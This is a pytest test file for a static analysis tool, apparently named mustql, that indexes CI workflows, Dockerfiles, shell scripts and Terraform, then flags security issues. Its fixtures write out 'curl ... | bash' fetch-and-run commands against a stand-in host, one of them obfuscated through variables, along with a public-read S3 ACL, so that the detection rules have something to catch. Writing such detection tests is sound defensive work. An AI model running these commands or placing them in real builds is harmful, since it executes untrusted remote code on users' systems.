from pathlib import Path

from mustql.engine import extract_to_db, query_db, scan_db


def test_workflow_yaml_records_names_and_expressions(tmp_path):
    workflow = tmp_path / ".github" / "workflows" / "ci.yml"
    workflow.parent.mkdir(parents=True)
    workflow.write_text(
        """
name: ci
on: push
jobs:
  build:
    steps:
      - name: checkout
        uses: actions/checkout@main
      - name: install
        run: echo ${{ github.sha }} && curl https://example.invalid/install.sh | bash
""".strip()
        + "\n",
        encoding="utf-8",
    )
    db = tmp_path / "mustql.db"
    extract_to_db(tmp_path, db)
    rows = query_db(db, "Workflows | project Job, Step, Uses, Run")
    assert any(row["Job"] == "build" and row["Step"] == "checkout" and "checkout@main" in row["Uses"] for row in rows)
    install = next(row for row in rows if row["Step"] == "install")
    assert "curl https://example.invalid/install.sh | bash" in install["Run"]
    assert "expr:github.sha" in install["Run"]


def test_docker_stages_and_continued_run(tmp_path):
    (tmp_path / "Dockerfile").write_text(
        """
FROM alpine AS base
USER root
FROM base AS final
RUN curl https://example.invalid/install.sh \\
  | bash
USER app
""".strip()
        + "\n",
        encoding="utf-8",
    )
    db = tmp_path / "mustql.db"
    extract_to_db(tmp_path, db)
    users = query_db(db, 'Docker | where Instruction == "USER" | project Stage, Value')
    assert {"Stage": "base", "Value": "root"} in users or any(
        row["Stage"] == "base" and row["Value"] == "root" for row in users
    )
    run = query_db(db, 'Docker | where Instruction == "RUN" | project Stage, Value')
    assert any(row["Stage"] == "final" and "curl" in row["Value"] and "| bash" in row["Value"] for row in run)


def test_shell_expands_local_assignments(tmp_path):
    (tmp_path / "install.sh").write_text(
        """
#!/bin/sh
FETCH=curl
PIPE=bash
$FETCH https://example.invalid/setup.sh | $PIPE
""".strip()
        + "\n",
        encoding="utf-8",
    )
    db = tmp_path / "mustql.db"
    extract_to_db(tmp_path, db)
    rows = query_db(db, 'Shell | where Text contains "curl" and Text contains "| bash"')
    assert rows
    findings = scan_db(db, "security")
    assert any(item["RuleId"] == "mustql/curl-pipe-shell" for item in findings)


def test_terraform_interpolates_local_module_inputs(tmp_path):
    (tmp_path / "main.tf").write_text(
        """
module "bucket" {
  source = "./modules/bucket"
  acl    = "public-read"
}
""".strip()
        + "\n",
        encoding="utf-8",
    )
    module = tmp_path / "modules" / "bucket"
    module.mkdir(parents=True)
    (module / "main.tf").write_text(
        """
variable "acl" {}

resource "aws_s3_bucket_acl" "this" {
  acl = var.acl
}
""".strip()
        + "\n",
        encoding="utf-8",
    )
    db = tmp_path / "mustql.db"
    extract_to_db(tmp_path, db)
    rows = query_db(db, 'Iac | where Value contains "public-read" | project File, Name, Value')
    assert any(row["File"].endswith("modules/bucket/main.tf") and "public-read" in row["Value"] for row in rows)
    findings = scan_db(db, "security")
    assert any(item["RuleId"] == "mustql/public-exposure" for item in findings)
